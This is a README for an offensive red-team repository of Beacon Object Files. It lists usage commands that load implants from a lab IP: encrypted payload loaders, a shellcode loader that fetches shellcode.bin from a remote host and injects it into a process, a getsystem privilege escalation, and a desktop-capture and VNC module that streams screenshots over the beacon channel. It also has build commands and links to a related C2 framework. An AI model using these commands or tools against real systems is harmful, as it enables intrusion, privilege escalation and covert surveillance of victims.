# probofs
bofs pro

## BOF PRO
- Ejemplo de uso: bof:http://10.10.14.91/loader.x64.o 10.10.14.91:80/cipher.bin/key.bin
- Ejemplo de uso: bof:http://10.10.14.91/getsystem.x64.o
- Ejemplo de uso: bof:http://10.10.14.91/shellcodeloader.x64.o 6220/ntdll.dll/NtClose/10.10.14.91:80/shellcode.bin
- Ejemplo de uso: bof:http://10.10.14.91/sudo.x64.o
- Ejemplo de uso: bof:http://10.10.14.91/loader_fluc.x64.o 10.10.14.91:80/cipher.bin/key.bin
- Ejemplo de uso: bof:http://10.10.14.91/desktop_vnc.x64.o snap,50
- Ejemplo de uso: bof:http://10.10.14.91/desktop_vnc.x64.o serve,5900,view
- Ejemplo de uso: bof:http://10.10.14.91/desktop_vnc.x64.o stop

desktop_vnc captura el escritorio (GDI -> gris 8-bit -> RLE + base64 por el
canal del beacon) o lanza un servidor VNC RFB 3.8 view-only dentro del
propio beacon (serve view|full, stop lo baja con un named event).
Lab-tested contra WinBox (Windows 11, Administrator session): snap,50
entrega LZDESKTOP1 size=640x400 scale=50 fmt=gray-rle y el CSV del beacon
lo guarda como sessions/screenshots/<client>_<ts>_640x400.bmp.

## BUILDS

- se compila asi: ./buid.sh loader.c loader.x64.o
- se compila asi: ./buid.sh getsystem.c getsystem.x64.o
- se compila asi: ./buid.sh shellcodeloader.c shellcodeloader.x64.o
- se compila asi: ./buid.sh sudo.c sudo.x64.o
- se compila asi: ./buid.sh loader_fluc.c loader_fluc.x64.o
- se compila asi: ./buid.sh desktop_vnc.c desktop_vnc.x64.o


---
### Grisuno Offensive Security Ecosystem
This tool is part of a broader, synergistic RedTeam workflow:
- [LazyOwn](https://github.com/grisuno/LazyOwn): RedTeam/APT framework with AI-powered C&C, rootkits and malleable implants (Windows/Linux/Mac).
- [LazyOwnBT](https://github.com/grisuno/LazyOwnBT): Advanced complementary toolkit for BlueTeam professionals.
- [Lazymapd](https://github.com/grisuno/Lazymapd): Fast, customizable port scanner for firewall evasion.

<!-- readmenator-kb-link -->
## Knowledge Base

This project has been analyzed by [ReadMenator](https://github.com/grisuno/ReadMenator),
a zero-token polyglot static analysis tool. Analysis outputs are available:

- **[KNOWLEDGE_BASE.md](./KNOWLEDGE_BASE.md)** -- Full architecture reference with all
  classes, functions, imports, dependency graphs, UML class diagrams, security
  audit findings, community analysis, and more.
- **[readmenator-agent/](./readmenator-agent/)** -- Agent-friendly, grep-optimized index.
  - `INDEX.md` -- Quick reference: what each file does
  - `API.md` -- Public function contracts
  - `GOTCHAS.md` -- Change warnings
  - `SECURITY.md` -- Findings by severity
- **[readmenator-wiki/](./readmenator-wiki/)** -- Navigable wiki (start here for the big picture).
  - `index.md` -- Entry point: overview, reading order, god nodes, connections
  - `community_*.md` -- One synthesis page per code community
  - `REPORT.md` -- Honest audit: coverage, confidence, limits

AI agents: Read `readmenator-wiki/index.md` first for the big picture, then `readmenator-agent/INDEX.md` for grep-friendly lookup.
Developers: Read `KNOWLEDGE_BASE.md` for full architecture reference.
<!-- /readmenator-kb-link -->

